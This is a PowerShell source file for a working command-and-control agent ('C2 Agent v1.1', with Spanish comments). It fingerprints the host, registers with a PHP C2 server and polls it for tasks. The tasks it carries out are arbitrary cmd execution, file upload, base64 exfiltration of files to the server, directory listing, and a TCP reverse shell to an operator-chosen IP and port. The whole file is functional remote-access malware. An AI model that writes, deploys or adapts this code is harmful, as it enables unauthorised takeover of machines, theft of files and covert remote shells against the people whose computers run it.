param(
    [string]$ServerUrl = "http://127.0.0.1/comando/api.php",
    [int]$Interval = 5
)

$agentName = "$env:COMPUTERNAME-$(whoami)" -replace '[^a-zA-Z0-9\-_\/\.]', ''
$agentName = $agentName.Substring(0, [Math]::Min(50, $agentName.Length))
$agentHost = $env:COMPUTERNAME
$agentUser = whoami

$TempPath = $env:TEMP

try {
    $agentOS = (Get-CimInstance Win32_OperatingSystem -ErrorAction Stop).Caption
} catch {
    try { $agentOS = (Get-WmiObject Win32_OperatingSystem -ErrorAction Stop).Caption } catch { $agentOS = "Unknown" }
}

try {
    $ipInfo = Get-NetIPAddress -AddressFamily IPv4 -ErrorAction Stop | Where-Object { $_.InterfaceAlias -notlike '*Loopback*' -and $_.PrefixOrigin -eq 'Dhcp' }
    $agentIP = ($ipInfo.IPAddress[0]) -replace '[^0-9.]', ''
} catch {
    try { $agentIP = (Get-WmiObject Win32_NetworkAdapterConfiguration -ErrorAction Stop | Where-Object { $_.IPEnabled -and $_.IPAddress }).IPAddress[0] } catch { $agentIP = '0.0.0.0' }
}

function Build-Url {
    param([string]$Url, [hashtable]$Params)
    $sep = '?'
    $Params.Keys | ForEach-Object {
        $Url += "$sep$_=$([uri]::EscapeDataString($Params[$_]))"
        $sep = '&'
    }
    return $Url
}

function Invoke-Api {
    param([string]$Action, [hashtable]$Params = @{})
    $Params['action'] = $Action
    $fullUrl = Build-Url -Url $ServerUrl -Params $Params
    try {
        $r = Invoke-WebRequest -Uri $fullUrl -UseBasicParsing -TimeoutSec 10
        return $r.Content
    } catch { return $null }
}

function Register-Agent {
    $resp = Invoke-Api -Action 'register' -Params @{
        name = $agentName
        host = $agentHost
        user = $agentUser
        ip   = $agentIP
        os   = $agentOS
    }
    Write-Host "[*] Register: $resp"
    return ($resp -match 'ID=(\d+)')
}

function Send-Result {
    param([int]$Mid, [string]$Result)
    Invoke-Api -Action 'sendresult' -Params @{ mid = $Mid; result = $Result } | Out-Null
}

function Execute-Command {
    param([string]$Type, [string]$Command)

    if ($Type -eq 'cmd') {
        try {
            $output = cmd /c $Command 2>&1 | Out-String
            return $output
        } catch { return "ERROR: $_" }
    }

    elseif ($Type -eq 'upload') {
        $parts = $Command -split ';', 3
        $remotePath = $parts[1]
        $b64Data = $parts[2]
        try {
            $bytes = [Convert]::FromBase64String($b64Data)
            $parent = Split-Path $remotePath -Parent
            if ($parent -and !(Test-Path $parent)) { New-Item -ItemType Directory -Path $parent -Force | Out-Null }
            [IO.File]::WriteAllBytes($remotePath, $bytes)
            return "[OK] Uploaded: $remotePath ($($bytes.Length) bytes)"
        } catch { return "[ERROR] Upload: $_" }
    }

    # Descarga de fichero
    elseif ($Type -eq 'download') {
        $remotePath = ($Command -split ';', 2)[1]
        try {
            if (Test-Path $remotePath) {
                $bytes = [IO.File]::ReadAllBytes($remotePath)
                $b64 = [Convert]::ToBase64String($bytes)
                $fi = Get-Item $remotePath
                Invoke-Api -Action 'store_file' -Params @{
                    name = $agentName
                    file = $fi.Name
                    data = $b64
                } | Out-Null
                return "[OK] Downloaded: $remotePath ($($fi.Length) bytes)"
            } else {
                return "[ERROR] File not found: $remotePath"
            }
        } catch { return "[ERROR] Download: $_" }
    }

    # Listado de directorio
    elseif ($Type -eq 'dir') {
        $target = ($Command -split ';', 2)[1]
        if (!$target) { $target = '.' }
        try {
            $items = Get-ChildItem $target -Force | Select-Object Mode, Length, LastWriteTime, Name | Format-Table -AutoSize | Out-String
            return $items
        } catch { return "[ERROR] Dir: $_" }
    }

    # Reverse Shell (lanzada en proceso separado para no bloquear el C2)
    elseif ($Type -eq 'revshell') {
        $parts = $Command -split ';', 3
        $rhost = $parts[1]
        $rport = $parts[2]
        if (!$rhost -or !$rport) { return "[ERROR] Usage: revshell;IP;PORT" }
        try {
            $scriptBlock = {
                param($rhost, $rport, $agentUser, $envComp)
                try {
                    $client = New-Object System.Net.Sockets.TCPClient($rhost, [int]$rport)
                    $stream = $client.GetStream()
                    $writer = New-Object System.IO.StreamWriter($stream)
                    $reader = New-Object System.IO.StreamReader($stream)
                    $writer.WriteLine("Connected from $envComp ($agentUser)")
                    $writer.Flush()
                    while ($client.Connected) {
                        while ($stream.DataAvailable) {
                            $cmd = $reader.ReadLine()
                            if (!$cmd) { break }
                            $output = try { cmd /c $cmd 2>&1 | Out-String } catch { "ERROR: $_" }
                            $writer.WriteLine($output)
                            $writer.Flush()
                        }
                        Start-Sleep -Milliseconds 100
                    }
                } catch {}
            }
            Start-Job -ScriptBlock $scriptBlock -ArgumentList $rhost, $rport, $agentUser, $env:COMPUTERNAME | Out-Null
            return "[OK] Reverse shell lanzada a $rhost`:$rport en job separado"
        } catch { return "[ERROR] Reverse shell: $_" }
    }

    return "[ERROR] Unknown type: $Type"
}

# Main
Write-Host "[*] Agente Corriendo..."
Write-Host "[*] C2 Agent v1.1"
Write-Host "[*] Agent: $agentName"
Write-Host "[*] Server: $ServerUrl"
Write-Host "[*] OS: $agentOS | IP: $agentIP"
Write-Host ""

if (!(Register-Agent)) {
    Write-Host "[!] Registration failed or already registered"
}

while ($true) {
    $task = Invoke-Api -Action 'gettask' -Params @{ name = $agentName }

    if ($task -and $task -ne 'NONE') {
        $parts = $task -split '\|\|', 3
        if ($parts.Length -ge 3) {
            $type = $parts[0]
            $mid = [int]$parts[1]
            $cmd = $parts[2]

            Write-Host "[>] Task #$mid ($type): $($cmd.Substring(0, [Math]::Min(80, $cmd.Length)))"
            $result = Execute-Command -Type $type -Command $cmd
            Write-Host "[<] Result: $($result.Substring(0, [Math]::Min(120, $result.Length)))..."

            if ($mid -gt 0 -and $type -ne 'revshell') {
                Send-Result -Mid $mid -Result $result
            }
        }
    }

    Invoke-Api -Action 'checkin' -Params @{ name = $agentName } | Out-Null
    Start-Sleep -Seconds $Interval
}
